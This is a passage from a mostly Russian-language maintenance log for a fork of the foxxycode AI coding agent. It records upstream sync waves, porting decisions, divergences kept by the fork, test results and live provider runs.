| `fix(llm): cut a stalled stream at the provider and carry the answer on` | #298 (`3b98e2e3`) | `1.1.47` | один stall guard на уровне провайдера, ключ `llm_stream_idle_timeout_ms` (алиас `llm_stall_timeout_ms`), галочка `llm_continue`, бюджет и паузы продолжения; общий пул транспортов; игла RST_STREAM |
| `feat(agent): carry an answer a provider cut on, and say why a turn stopped short` | #351 (`61d59d40`, часть) | `1.2.9` | продолжение ответа после 5xx или обрыва, `StopNotice` о лимите шагов и выхода модели |
| `docs: a registry of the decisions the fork keeps over upstream` | — (форк) | — | реестр: правило `.claude/rules/upstream-divergences.md`, метки `// fork(<id>)`, `internal/forkguard` |

### Решения по волне

| Вопрос | Решение |
| --- | --- |
| Stall guard | Один, по-форковому: сбрасывается каждым кадром с данными (текст, reasoning, аргументы тулов, usage), keep-alive и пустые кадры не считаются; режет поток и продолжает ответ; лестница 1/3/5 для вызова без вывода остаётся под `llm_stall_retry` |
| Галочка | `agent.llm_continue` (вкл.) управляет всем после частичного ответа: stall, обрыв, 5xx. Выключена — ход завершается на обрыве, как в upstream 1.1.47 |
| Имя таймаута | Канон — `llm_stream_idle_timeout_ms` (upstream), `llm_stall_timeout_ms` читается алиасом |
| Бюджет | Один на ход, `llm_continue_max` (3), вне `max_turns`, с детектором повторов |
| Паузы | Два настраиваемых списка: `llm_continue_stall_delays_ms` ([0]) и `llm_continue_error_delays_ms` ([5000, 20000]); Retry-After — до `llm_continue_retry_after_max_ms` (120000) |
| StopNotice | Уведомление стримится в ответ и пишется в транскрипт; `StopNotice` — только `meta.stop_notice`, remote-клиент и отчёт субагента; Telegram, консоль и `-p` не печатают повторно, в UI-лог не пишется |
| Прочее из 1.2.9 | Не берём: #322, `max_turns: 0`, удаление `max_tokens_per_turn`, Devin; `max_turns` по умолчанию — 30 |
| `/resume` | Как upstream: все сессии сервера, риск описан в `docs/surfaces/gateway.md` |
| Сессия в двух процессах | Перечитывать перед ходом, в этом же PR |
| Транспорт | Общий пул, как upstream, но из форковых прокси-хелперов, с пингами #125 и за debug-обёрткой |
| Порядок | Сначала #123, #124 и #125, порт — поверх свежего main |
| Как сохранить решения | Все четыре способа: правило с `paths`, таблица здесь, метки в коде, тесты-стражи + `internal/forkguard` |

### Расхождения с upstream

Все — в «Реестре постоянных расхождений» в начале файла (`stall-guard-layer`, `continue-path`,
`continue-budget`, `stall-timeout-alias`, `stop-notice-transcript`, `max-turns-default`,
`session-disk-refresh`, `transport-debug-wrap`, `deferred-351`); `progress-chunks` и
`switch-enable-alias` перенесены туда из более ранних волн. Кроме того:

- Сценарий upstream «stall до первого кадра повторяется внутри провайдера» переписан: у форка
  guard стоит снаружи ретрай-обёртки, а перевыпуск и лестница принадлежат агенту.
- Фича `turn_end_reasons.feature` адаптирована: сценарий «без лимита шагов» стал «незаданный
  лимит — 30 шагов», уведомление проверяется в транскрипте и в результате, пауза — по анонсу
  парковки.
- `TestTransportFailureAfterDeltasIsNotReplayed` закреплял старое окончание хода; теперь он
  проверяет, что ответ продолжается без повтора запроса, а `llm_continue: false` возвращает
  прежнее.

### Нашлось по дороге

- Прямые маршруты модели (`/v1/chat/completions`, describe) и copilot памяти никогда не получали
  `providers[].timeout_ms` — теперь получают, как у upstream.
- `transport.go` upstream, взятый как есть, сломал бы все провайдеры за прокси: он
  приводит транспорт к `*http.Transport`, а у форка он обёрнут в debug-слой.
- Отчёт субагента, остановленного лимитом, вернул бы родителю уведомление вместо ответа
  (`subagentReport`).
- Строка описания Gherkin-фичи, начинающаяся с `#255`, — это комментарий, и он ломает разбор.
- Память о `TurnLockHeld` на Windows устарела: это настоящий `LockFileEx`.
- Прогон в OpenIDE на NeuralDeep через ретранслятор, который рвёт соединение посреди ответа, нашёл две
  дыры recovery: на Windows сброс приходит как WSAECONNRESET (`wsarecv: An existing connection was
  forcibly closed by the remote host`), который `syscall.ECONNRESET` не узнаёт, и ход падал с
  потерей текста; а текст, сохранённый путём ошибки, не обрезался до конца строки, и модель
  повторяла начатую строку. Оба исправлены, тесты `TestConnectionResetMidAnswerIsTransient` и
  `TestTransportFailureMidLineKeepsTheTextUpToTheLastLineEnd`.
- Под нагрузкой полного прогона на Windows `TestConfigReloadBroadcastFeature` однажды упал на
  `rename … config.yaml.bak: Access is denied` (файл держал другой процесс); отдельно проходит,
  к порту не относится.

---

## Волна `2792691e → f35b2943` (теги `1.1.48`–`1.1.50`)

- **1.1.48:** передача запросов разрешений фонового субагента после завершения родительского хода через HTTP, CLI, `serve` и Telegram; каталог определений и подтверждений в Settings; карточка разрешения в чате и Tasks. Сохранены форковые trust-gates и маршруты, авторизующие project-local определения.
- **1.1.49:** запуск заданий планировщика как фоновых агентных задач под постоянной сессией задания; история, отмена, очистка, лимиты, статусы, панель запусков в SPA, поля агента и режима разрешений. Прямой `foxxycode http` запускает daemon после создания менеджера сессий. По решению владельца старые top-level `sched_`-запуски остаются доступными через `GET /foxxycode/scheduler/jobs/{job_id}/runs`, а их время и исход не теряются при повторной записи сессии. Старые sidecar-файлы и поля задания читаются прежним кодом; новый запуск создаёт сессию задания без миграции истории.
- **1.1.50:** проверка TypeScript и все сборочные теги в lint-gate, исправления типов SPA и условия последнего сообщения `/v1/chat/completions`. Форковый CI уже выполнял отдельный SPA suite; дублирующий шаг не добавлен.
- **Проверки:** полный прогон `external/scheduler/...`, `external/httpserver`, `internal/session`, `internal/forkguard` со всеми тегами; `internal/config` и `internal/platform`; 265 файлов / 2151 тестов SPA; TypeScript; сборка встроенных UI-ресурсов; генератор документации; три прохода `golangci-lint` (без тегов, все теги без `ui`, все теги). При попытке `go test` по всему дереву выявлены два старых теста, зависящих от окружения: `internal/skills/TestSyncFromLocalMarketplaceGit` обращается к недоступному в sandbox GitHub, `internal/tools/shell/TestForegroundTimeoutDoesNotWaitOnAPipeHoldingGrandchild` оставляет дочерний процесс, который на Windows блокирует очистку `t.TempDir`. Остальные пакеты полного прогона прошли. Снимки схемы обновлены после проверки их регрессионными тестами.

---

## Волна `f35b2943 → 11b10bb1` (тег `1.1.51`)

- Портирована архитектура memory subagent: фоновый системный агент с отдельной сессией и задачей, ограниченным набором инструментов, ожиданием отчёта и доставкой в контекст текущего хода. Старые заметки и настройки `memory.model`, `memory.dir`, лимиты и `memory.fallback_models` продолжают читаться; новые настройки ожидания, таймаута и хранения запусков добавлены в схему и UI.
- Старые `memory_phase`, `memory_chunk`, `memoryTurns` и карточка copilot заменены событием `memory_run`, статусом ожидания и записью в Tasks. Существующие файлы заметок памяти сохраняются на прежних путях.
- Форковая политика длительного повтора недоступного провайдера сохранена для обычного хода. По решению владельца для memory child она отключена: после исчерпания цепочки fallback агент завершает задачу без минутного ожидания.
- Проверены `TestMemorySubagentFeature` (17 сценариев), HTTP memory BDD, компиляция обычных пакетов, типизация UI и 2147 UI-тестов (после исправления локализации схемы); документация и опубликованная схема обновлены.

---

## Волна `11b10bb1 → 1.1.52` (режимы прокси)

- `providers[].proxy` и `gateways.telegram.proxy` принимают `inherit`, `none` и URL. Все запросы провайдера, включая список моделей, лимиты и вход, используют его настройку.
- Сохранены форковые транспорт, системный прокси Windows, debug-обёртка, пул соединений и обход `NO_PROXY`/loopback для URL. UI совмещает переключатель прямого подключения с форковым редактором URL и маскировкой пароля.
- Проверены конфигурация, LLM и прокси-сценарии, dry-run, Telegram gateway, типизация UI и сценарии настроек; опубликованная JSON Schema и документация обновлены.

---

## Волна `1.1.52 → 934a69e0` (тег `1.1.53`)

- Портированы счётчик времени и токенов текущего хода, показ фоновых задач в живом статусе, `/tasks` в консоли и карточки задач в веб-панели. Карточки раскрываются на месте; управление задачами находится в заголовке чата.
- Сохранены форковые экспорт из заголовка, запросы разрешения фонового дочернего агента в чате и его карточке, переход к дочернему чату, а также поток событий для IntelliJ. Прокси на loopback по решению форка обходится и при входе в NeuralDeep/Codex.
- Проверены Go-пакеты агента, сессий, фоновых задач и удалённого клиента, полный HTTP-регресс, типизация UI, 2221 из 2222 UI-тестов до исправления последнего CSS-правила (после исправления сценарий прошёл), документация и `forkguard`. Встроенные ресурсы UI пересобраны.

---

## Волна `934a69e0 → 0673dfa7` (тег `1.1.54`)

- Единый `BackgroundWaker` пробуждает сессию после `notify_on_finish` для CLI, ACP, HTTP, `serve` и Telegram. Поверхность, владеющая разговором, получает ход первой; при отсутствии подключённой поверхности менеджер сохраняет результат в транскрипт.
- Форковая блокировка хода по-прежнему сразу возвращает `session_busy` обычному запросу. Waker повторяет попытку до освобождения сессии и только после захвата блокировки открывает HTTP composer relay: текущий поток не прерывается, а просматривающий чат видит пробуждённый ход. Новые запросы разрешений в таком ходе доступны через relay и переживают перезагрузку вкладки в текущем процессе.
- Сохранены форковые очереди CLI, `Queued` и `Compacted` в API, `NoTimeout` для долгоживущих команд, маршруты и документация IDE. Старые тесты ожидания занятой сессии переведены на центральный waker; сценарий ошибки команды исправлен для Windows shell.
- Проверены TypeScript и 2237 UI-тестов, собраны встроенные ресурсы SPA, `docsgen` и `forkguard`. Go-пакеты со всеми новыми тегами компилируются; целевые тесты пробуждения для агента, `serve`, HTTP, CLI и Telegram прошли. Полный Go-регресс остаётся финальным гейтом после переноса всех тегов до `1.1.61`.

---

## Волна `0673dfa7 → ea0f61c3` (тег `1.1.55`)

- Портирован единый разбор `@` для файлов, каталогов, диапазонов строк, сессий, правил, дочерних агентов и URL. Клиенты CLI, ACP, HTTP и веб-панель получают один механизм поиска и прикрепления ресурсов; очередь разрешает упоминания при чтении сообщения.
- Сохранены форковые диапазоны вставленного текста IDE и `@terminal[:name]`: терминал разворачивается из состояния IDE, а файловый resolver его пропускает. Пустые ресурсы пользователя по-прежнему проходят через общий декодер `internal/textenc`.
- По решению владельца упоминание бинарного файла прикрепляет пояснение о том, почему тело не включено; явное бинарное вложение отклоняется. Обновлены BDD и старые тесты форка.
- Совмещены веб-композер и отображение `<foxxycode_attachment>` с форковым скрытием IDE-контекста. 2327 UI-тестов, TypeScript, Chromium 104 сборка, документация, `forkguard` и целевые Go-тесты зелёные. Полный Go-регресс остаётся финальным гейтом после `1.1.61`.

---

## Волна `ea0f61c3 → 4e9c63d3` (тег `1.1.56`)

- Портирована встроенная документация: `docs/nav.yaml` и страницы в бинарнике, поиск и чтение через `foxxycode docs`, инструменты агента, F1 в консоли, HTTP API и веб-читатель. `/docs` в композере открывает читатель через существующее форковое меню команд; упоминания страниц доступны и в сообщениях.
- Сохранены форковые команды, инструменты SVN и `session_describe`, HTTP-маршруты, очередь сообщений и терминальный контекст IDE. Навигация сверена с фактическим именем страницы `foxxycode-and-coddy.md`; встроенные ресурсы SPA пересобраны с проверкой Chromium 104.
- По решению владельца публичные ссылки из бинарника, API и читателя ведут на `https://hijera.github.io/foxxy-agent/<slug>.md`. Изображения и записи читатель берёт из `hijera/foxxy-agent` на GitHub. Старый адрес upstream остаётся допустимой записью ссылки при чтении, чтобы не ломать сохранённые ссылки.
- Проверены 2374 UI-теста, типизация, целевые Go-пакеты, генератор документации, схема конфигурации и `forkguard`. Полный Go-регресс остаётся финальным гейтом после `1.1.61`.

---

## Волна `4e9c63d3 → 1.1.57` (тег `1.1.57`)

- Портированы команды настроек с ограничением по числу ходов, снимок настроек с версией и синхронизация между CLI, ACP, HTTP, Telegram и веб-панелью. Обычный `permission_mode` после перезапуска возвращается к конфигурации; для дочерней сессии разрешение сохраняется в её метаданных.
- Сохранены `/docs` как команда читателя документации и `/mode docs` с переключателем Mode как способ выбрать режим docs. Единый каталог `/foxxycode/slash-commands` содержит настройки, действия и навыки; `/foxxycode/commands` оставлен для клиентов, которым нужны варианты и текущие значения.
- Совмещены правила форка для обновления сессии с диска, обработки остановки ответа и пяти режимов. Добавлены страница настроек и скриншоты, обновлены OpenAPI, HTTP-справка и схема конфигурации.
- Проверены 2384 UI-теста, TypeScript, сборка SPA для Chromium 104, docsgen, forkguard и lint. Целевые Go-тесты настроек, HTTP и CLI прошли; полный Go-регресс продолжается при завершении всей серии тегов.

---

## Волны `1.1.57 → 1.1.60` (теги `1.1.58`–`1.1.60`)

- `1.1.58`: шаги BDD веб-панели проверяют, что Vitest действительно выполнил хотя бы один тест, а не пропустил все по устаревшему имени.
- `1.1.59`: стабилизированы тесты CLI и синхронизации настроек HTTP; чтение события настроек ждёт поток вместо гонки с ответом POST.
- `1.1.60`: пул фоновых задач читает изменяемые сведения об агенте под блокировкой. Добавлены запуск `make test-race` и CI-задание с детектором гонок; сохранены форковые блокировки в тестах scheduler и транспорта.
- Пройдены целевые Go-тесты пула, CLI, HTTP, Telegram, scheduler и транспорта, а также docsgen.

---

## Волна `1.1.60 → 4b091359` (тег `1.1.61`)

- Портирован провайдер Devin: вход через браузер или Devin CLI, хранение токенов, обновление авторизации, получение списка моделей, потоковые ответы и выход. Добавлены `internal/devinfake`, BDD входа и диалога, настройки в схеме, CLI, справке и мастере конфигурации. Транспорт запросов проходит через форковые настройки прокси и debug-обёртку.
- Сохранены форковый идентификатор клиента NeuralDeep `coddy`, прямое подключение к loopback при входе и правила сессий. Тестовые стенды на Windows изолированы от внешнего GitHub, а дочерний процесс команды не удерживает временный каталог теста. Проверка `golangci-lint` и генератор документации прошли.
- Живой `foxxycode cli` с NeuralDeep: `--dry-run` показал 0 ошибок и 0 предупреждений; модель `gpt-oss-20b` ответила на запрос. В запущенном sandbox IntelliJ плагин открыл панель, отправил запрос через JCEF и показал ответ `LIVE_OK_1161`; снимок прогона хранится в локальном `editors/intellij/build/uiconsole/` и не включён в документацию, поскольку эта волна не меняет UI панели.
- Первый полный Go-прогон с релизными тегами прошёл все пакеты, кроме `external/ui`: в двух BDD шагах стояли старые имена Vitest-тестов. После исправления весь `external/ui` прошёл отдельно (`111.6s`); повторный обход всего дерева Go застрял до запуска следующих пакетов и был остановлен. Обычный Go-прогон без тегов прошёл отдельно. Полный Vitest: 271 файл, 2385 тестов. TypeScript, docsgen, forkguard и три набора lint прошли.
- Linux CI обнаружил десять Go-файлов серии `1.1.51`–`1.1.60`, где `gofmt` отличался от содержимого коммитов; Windows-чекаут с CRLF не позволял заметить это командой `gofmt -l` в worktree. Все десять файлов отформатированы отдельным follow-up-коммитом.

---

## Synchronization through upstream 1.2.1 (2026-10-07)

| Field | Value |
| --- | --- |
| Fork base | Latest `origin/main`, `530c1bf78bfca863186fa504c31a29d67b6fe036` |
| Upstream range | `4b091359e027df31acf00d32378f112b8af4dba6` (exclusive, 1.1.61) to `75c31bcc0b726a46386b0977fee997353f62a9a1` (inclusive, 1.2.1) |
| Implementation | Core/CLI/HTTP `4af77e86e1857a2b9849bc92660b8208d6583b0e`; UI `71ad3dec4a861415eecad17e1205f90a49ee9123`; docs `6a7aa79e4ca74ed0d68068dcebb134b7ba20fcd8` |
| Accounting | 38 constituent commits and 10 PR merges adapted; 6 overlapping integration merges reviewed and skipped. Full decisions are in `ports.yaml`. |
| Validation | `make test` (all Go packages and 2553 UI tests), `make lint`, `make check-windows`, `make lint-windows`, `make docs-check`, schema republication check and real-browser layout checks pass. PR CI owns the tag matrix and race detector. |
| Live UI | Real HTTP server, compiled embedded SPA and local preview server; 390/1280 px, dark/light before/after captures on `screenshots` at `418ecf37e9261d7048c344de410c5bb37f87e926`. No live paid-provider request. |
| Limits | Windows WebKit's three short-window overscroll checks fail identically on the pinned fork base and port. Local race needs an unavailable C compiler. CLI progress was captured through a real Ubuntu WSL pty using Linux binaries from the pinned base and port. Codex/Devin quota visuals need managed provider credentials; adapter/cache and presentation tests pass. |
| Open backlog | The existing partial/deferred PR #351 entries remain open and are outside this target. |

The wave adds file/stdin CLI input, per-call compaction models, phone input/layout,
`preview_server`, file-argument progress, stable boot routing, background/MCP activity,
the shared image viewer, SVG chevrons, bounded shared retries and Codex/Devin quotas.
All owner decisions remain guarded: file input uses `textenc`, stdin stays UTF;
both engines compact with a named model; `ui.send_mode` and editor behavior remain;
unanswered recovery preserves useful steps and has a shared retry allowance;
interrupted answers have a separate continuation allowance; assets still serve regular
files while refusing symlinks. Existing background command timeout policy stays intact.

---

## Previous synchronization (1.1.61)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-30 (порт) |
| **Синхронизировано до upstream** | `4b091359` (`1.1.61`, 2026-09-19), плюс из `7755751c` (`1.2.9`) ранее взяты provider recovery и `StopNotice` (#351) — см. `deferred-351` в реестре |
| **Ближайший upstream-тег** | `1.1.61` |
| **Наш коммит-порт** | ветка `codex/upstream-1.1.61`, последовательные коммиты для тегов `1.1.50`–`1.1.61` |
| **Гейты** | Все Go-пакеты, кроме `external/ui`, прошли в первом общем запуске с релизными тегами; весь `external/ui` прошёл отдельно после исправления BDD. Go без тегов, 2385 UI-тестов, TypeScript, сборка UI, генератор документации, forkguard и три набора lint прошли. Матрица тегов остаётся за CI. |
| **Живой прогон** | NeuralDeep через CLI и реальный IntelliJ/JCEF: ответ `LIVE_OK_1161`; более ранний прогон HTTP с `scheduler` см. в волне `1.1.50`. |
| **Отложенные follow-up** | остаток #351 из `1.2.9` — см. `deferred-351` в реестре |

---

## Предыдущая синхронизация (`04198c85 → e8c15305`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-23 (порт), 2026-09-24 смерджен (#121 = 0.3.18) |
| **Синхронизировано до `upstream/main`** | `e8c15305` (2026-09-18) |
| **Ближайший upstream-тег** | `1.1.45` (аннотированный объект `008a09ba`) |
| **Наш коммит-порт** | один PR, четыре коммита; см. таблицу волны выше |
| **Гейты** | `go test` со всеми тегами (`http,ui,scheduler,memory,cli,browser,gateway,swarm`, 67 пакетов) и без тегов; `make lint` (0 issues на всех наборах тегов), `make lint-windows`, `make check-windows`, `make docs-check`, `make site-schema-check`. SPA-часть `make test` (vitest): 2060 из 2064, четыре CSS-теста падают только на CRLF-чекауте Windows (см. «Нашлось по дороге»). Каждый новый тест upstream сначала запущен на коде до порта: терминальные состояния Codex, предупреждение `-t`, классификация TLS/dial и `allowed_updates` падали. Матрица тегов, Windows и macOS — в CI |
| **Живой прогон** | 2026-09-23, NeuralDeep (`qwen3.8-27b-noreason`, `gpt-oss-120b`), 15 из 15: тело запроса к провайдеру (debug capture) несёт `max_tokens`/`temperature` запроса, затем снова настроенные, `temperature: 0` и `max_completion_tokens`; расходящиеся лимиты, неизвестный уровень и уровень у модели без уровней — 400 без вызова провайдера; `reasoning_effort: high` доходит, без него — `reasoning_default` и `metadata.reasoning_effort`; поток с `finish_reason: length` и `[DONE]`; форковые enhance-prompt и ход агента; `config.yaml` не изменился; `-t` на codex-модели с `max_tokens` — предупреждение. Офлайн-стенд `examples/gateway/tg_e2e_offline.sh` проходит в Git Bash на Windows; с него же снят кадр страницы чата |
| **Отложенные follow-up** | нет |

---

## Предыдущая синхронизация (`45aee1ec → 04198c85`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-19 (порт) … 2026-09-22 (все PR смерджены: #115 = 0.3.12, #116 = 0.3.13, #117 = 0.3.15, #118 = 0.3.16) |
| **Синхронизировано до `upstream/main`** | `04198c85` (2026-09-19) |
| **Ближайший upstream-тег** | `1.1.41` (аннотированный объект `cb8a95c6`) |
| **Наш коммит-порт** | #115, #116, #117 и #118, стеком; см. таблицу волны выше |
| **Гейты** | на каждом PR: `make test` (экспресс-прогон: `ui-build`, `tsc` и vitest — к #118 это 254 файла и 2060 тестов, затем `go test` со всеми тегами), `make lint` (0 issues на всех наборах тегов), `make docs-check`, `make site-schema-check`. Матрица тегов, Windows и macOS — в CI |
| **Живой прогон** | На локальных заглушках (OpenAI-совместимая модель, SearXNG, фикстурное API) против собранных `http,ui`-бинарей каждой ветки — headless Chrome: кольцо контекста и строка компакции, неудавшийся «Стоп» (#115); «История» с тегами, закреплениями, меню фильтра и редактором тегов (#116); системный источник скилов, карточка разрешения `http_request` и его ответ (#117); кнопка «вниз», строка поиска, карточки планировщика (#118, с кадрами «до» на сборке #117). 2026-09-21 — NeuralDeep (набор `examples/httpserver` и точечные скрипты) и панели IDE вживую на сборках каждого PR |
| **Отложенные follow-up** | см. «Отложено» в разделе волны выше |

---

## Предыдущая синхронизация (`257a332b → 45aee1ec`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-14 (порт) … 2026-09-17 (все PR смерджены) |
| **Синхронизировано до `upstream/main`** | `45aee1ec` (2026-09-14) |
| **Ближайший upstream-тег** | `1.1.25` |
| **Наш коммит-порт** | #91 (0.2.93), #95 (0.2.94) и #100, стеком; см. таблицу волны выше |
| **Гейты** | на каждом PR: `make test` (экспресс-прогон: `ui-build`, `tsc` и vitest — к #100 это 230 файлов и 1725 тестов, затем `go test` со всеми тегами), `make lint`, `make docs-check`. Матрица тегов, Windows и macOS — в CI |
| **Живой прогон** | #91: конфиг из Блокнота, UTF-16 и строка ошибки на бинарях `main` и ветки. #95: инструкции оператора в промпте, строгий стрим, вход на `serve` и прямой локальный клиент `http`, таблица сессий с `cwd` — на локальной заглушке OpenAI. #100: строки инструментов на фикстурной сессии до и после (тёмная, светлая, русский, 390 px) и очередь сообщений на живом ходе против заглушки, которая держит первый ответ открытым, — headless Chrome; кадр консоли снят из её экранного буфера. 2026-09-14…15 на NeuralDeep (`gpt-oss-120b`, Windows): набор `examples/httpserver` на каждой ветке — #91 19 из 20, #95 19 из 21, #100 20 из 21; падал `http_e2e_hooks` (хук под `sh`, на `main` так же) и однажды `http_e2e_memory` (модель памяти не сохранила строку, три повтора прошли). Против бинаря `main`: строка ошибки, CRLF и UTF-16 при сохранении (#229), путь 8.3 в «Истории» (#215), строгий поток (#210), инструкции из home (#211, #212). На ветках: вход на `http` для прямого loopback, прокси, чужого `Host` и другого адреса (#230, 26 проверок), удаление сессий по `cwd` (#231), очередь на живом ходе и `session_busy` второго бэкенда (#240), worktree в репозитории (#236), вложенные и прежние `sub_*` бандлы (#233), `updatedAt` (#238), компакция opencode с кэшем сохранения (#237, на заглушке) |
| **Отложенные follow-up** | см. «Отложено» в разделе волны выше |

---

## Предыдущая синхронизация (`b1605996 → 257a332b`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-12 (порт) … 2026-09-14 (все PR смерджены) |
| **Синхронизировано до `upstream/main`** | `257a332b` (2026-09-12) |
| **Ближайший upstream-тег** | `1.1.1` |
| **Наш коммит-порт** | #82, #84, #85, #87, #88 и #89; #86 — вне upstream. См. таблицу волны выше |
| **Гейты** | на каждом PR после переноса на свежий `main`: `make test` (экспресс-прогон: `ui-build`, `ui-test` — к #88 это 217 файлов и 1575 vitest-тестов, затем `go test` со всеми тегами) и `make lint` (0 issues на всех наборах тегов). Матрица тегов, Windows и macOS — в CI |
| **Живой прогон** | NeuralDeep, изолированные home, ключ только через окружение. #84: ошибка с неверным ключом называет `provider "neuraldeep"` и адрес; в 57 живых вызовах сторож первого байта не сработал ни разу; на `gpt-oss-120b` 17 из 57 вызовов вернули одно рассуждение, из 10 таких эпизодов повтор сам выручил 3, подсказка после него — остальные 7, и все 8 ходов закончились полным ответом. #85: правила вложенных `AGENTS.md` подключаются по мере захода в папки — через агента из тестовой сборки плагина; старт первого чата в проекте на 736 тыс. записей — 23,5 с до порта, 0,4 с после. #87: `-t` и `--dry-run` на сломанном и рабочем конфиге, у `foxxycode http` в том виде, как его запускает плагин, и на настоящем `~/.foxxycode/config.yaml` только на чтение. #88: `foxxycode update` 0.2.79 → 0.2.81 на Windows и в WSL, с обновлением man-страницы и дополнений |
| **Отложенные follow-up** | см. «Отложено» в разделе волны выше |

---

## Предыдущая синхронизация (`2c0872c4 → b1605996`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-11 (порт) … 2026-09-12 (все PR смерджены) |
| **Синхронизировано до `upstream/main`** | `b1605996` (2026-09-10) |
| **Ближайший upstream-тег** | `1.0.29` |
| **Наш коммит-порт** | семь PR, все смерджены: `45aac4d9` (#70, `0.2.66`), `f1e0a13b` (#71, `0.2.67`), `0c9bef05` (#72, `0.2.68`), `b58ae156` (#74, `0.2.69`), `5f50cce1` (#75, `0.2.70`), `c65fa688` (#77, `0.2.71`), `e9b29207` (#78, `0.2.72`) — см. таблицу волны выше |
| **Гейты** | `go build` и `go test` на дефолтном наборе и на `http ui cli gateway scheduler memory browser swarm`; `make lint`, `lint-ui`, `lint-windows`, `check-windows`; vitest (217 файлов, 1573 теста на конец волны), `tsc`, `build:go` с проверкой Chromium 104; `make deb rpm` собран и распакован (права 0755 на `/usr/bin/foxxycode`, man, дополнения, лицензия) |
| **Живой прогон** | **сделан полностью, включая реальный ключ NeuralDeep.** Кольцо роя (реле + два узла на loopback): регистрация, heartbeat-поколения, топология, поиск сессий по флоту, вход в узел и возврат; на корне реле в рейле только «Главная / Рой / Настройки». Фоновый диспетчер и watch конфига (правка файла снаружи доезжает до API). На хабе: панель лимитов с живой квотой и кошельком, кадры `provider_usage`, `usage_limits_panel: false`, отозванный ключ без старых цифр, шесть форматов экспорта на обеих поверхностях, подсветка на семи темах, «Новая папка», хуки в тестовом проекте, device flow, комментарии в `config.yaml`, `config_reloaded`. Баннер ≥ 80 %, блокировка и ожидание сброса — через стаб, переигрывающий настоящий документ `/v1/limits`: живой аккаунт стоит на 0 % и 2 %, и туда не дотянуться, не сожгав квоту. Прогон нашёл четыре бага: три из кольца роя и сломанный вход в NeuralDeep |
| **Отложенные follow-up** | `/usage` и строка футера консоли (TUI, нужен терминал); скриншоты SPA в PR (экран роя снят, остальные нет); четыре PNG `docs/assets/screenshot-tool-previews*.png` (долг прошлых волн); `deb`/`rpm`/каска собраны и распакованы, но на живой Linux/macOS не ставились; вход через ChatGPT (`providers login codex`) не проверен — нет подписки |

---

## Предыдущая синхронизация (`7123d25a → 2c0872c4`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-09-06 |
| **Синхронизировано до `upstream/main`** | `2c0872c4` (2026-09-04) |
| **Ближайший upstream-тег** | `1.0.1` |
| **Наш коммит-порт** | ветка `claude/coddy-project-upstream-sync-3c908a`, шестнадцать коммитов (ACP permission / CLI reloader / ask-режим x3 / NeuralDeep endpoint / reasoning fetch / todo-превью / SwitchField / transcript perf / субагенты x4 / два follow-up) |
| **Живой прогон** | `neuraldeep` `qwen3.6-35b-a3b` по HTTP: субагенты (каталог, trust, foreground/background, read-only ребёнок, режимы родителя, удаление дерева), ask (9 тулов, 409 на runPlanSlug), Settings (reasoning fetch, endpoint-пикер); скриншоты headless-Chrome с живой сборки |
| **Отложенные follow-up** | вложить скриншоты в PR; риски волн `96c04fb → 6d46afe` и `12897ba → 1a84b37` (см. выше); четыре PNG `docs/assets/screenshot-tool-previews*.png` (долг прошлых волн) |

---

## Предыдущая синхронизация (`1a84b37 → 7123d25a`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-08-30 |
| **Синхронизировано до `upstream/main`** | `7123d25a` (2026-08-28) |
| **Ближайший upstream-тег** | `0.9.84` |
| **Наш коммит-порт** | ветка `claude/port-coddy-project-changes-9071af`, пять коммитов (reasoning-truncation / update-helper / status line / диски пикера / плюрализация+i18n-фиксы) |
| **Живой прогон** | Windows-тесты `internal/update` и `internal/platform` нативно на этой машине; smoke `foxxycode -v` / `update -h`; полный vitest (1074) + `test:layout` |
| **Отложенные follow-up** | скриншоты форкового пикера с уровнем дисков и live status line в CLI/SPA; четыре PNG `docs/assets/screenshot-tool-previews*.png` (долг прошлых волн); риски волн `96c04fb → 6d46afe` и `12897ba → 1a84b37` (см. выше) |

---

## Предыдущая синхронизация (`6666606 → 12897ba`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-08-16 |
| **Синхронизировано до `upstream/main`** | `12897ba` (2026-08-15) |
| **Ближайший upstream-тег** | `0.9.67` |
| **Наш коммит-порт** | ветка `claude/port-coddy-to-foxxy-agent-88352a`, пять коммитов (язык / мелочи / реле / SPA+вложения / консоль+remote) |
| **Живой прогон** | выполнен на `neuraldeep` — см. раздел волны (ретраи, cp1251, идентичность фоновых задач, hot-reload MCP, ConfirmDialog) |
| **Отложенные follow-up** | скриншоты ConfirmDialog со своего UI (панель браузера не композитит); четыре PNG `docs/assets/screenshot-tool-previews*.png`; четыре незакрытых «известных риска» волны `96c04fb → 6d46afe`; два новых риска этой волны (синхронный reload в HTTP-обработчике, неупорядоченные писатели `configuredMCPClients`) |

---

## Предыдущая синхронизация (`5e44bdb -> 0f2dbf1`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-08-03 |
| **Синхронизировано до `upstream/main`** | `0f2dbf1` (2026-08-03) |
| **Ближайший upstream-тег** | `0.9.53` |
| **Наш коммит-порт** | четыре коммита на ветке `claude/coddy-agent-upstream-sync-39e153` |
| **Отложенные follow-up** | четыре PNG `docs/assets/screenshot-tool-previews*.png`; четыре незакрытых «известных риска» волны `96c04fb → 6d46afe` |

---

## Предыдущая синхронизация (`6d46afe -> 5e44bdb`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-08-01 |
| **Синхронизировано до `upstream/main`** | `5e44bdb` (2026-07-31) |
| **Ближайший upstream-тег** | `0.9.49` |
| **Наш коммит-порт** | `f836c26`, `98c809a`, `9a8f668` плюс коммит SPA — ветка `claude/coddy-agent-port-test-14016f` |
| **Отложенные follow-up** | четыре PNG `docs/assets/screenshot-tool-previews*.png` — тянутся с волны `6666606 → 19754e8`, см. её раздел; плюс «Известные риски этой волны» выше |

---

## Предыдущая синхронизация (`6666606 → 19754e8`)

| Поле | Значение |
| --- | --- |
| **Дата** | 2026-07-25 |
| **Синхронизировано до `upstream/main`** | `19754e8` (2026-07-24) |
| **Ближайший upstream-тег** | `0.9.43` |
| **Наш коммит-порт** | `323ba32` (волна A: `usage_update`) + волна B (tool previews) — ветка `claude/sync-foxxy-coddy-agents-c89f5c` |
| **Отложенные follow-up** | четыре PNG `docs/assets/screenshot-tool-previews*.png` (см. выше) |

---

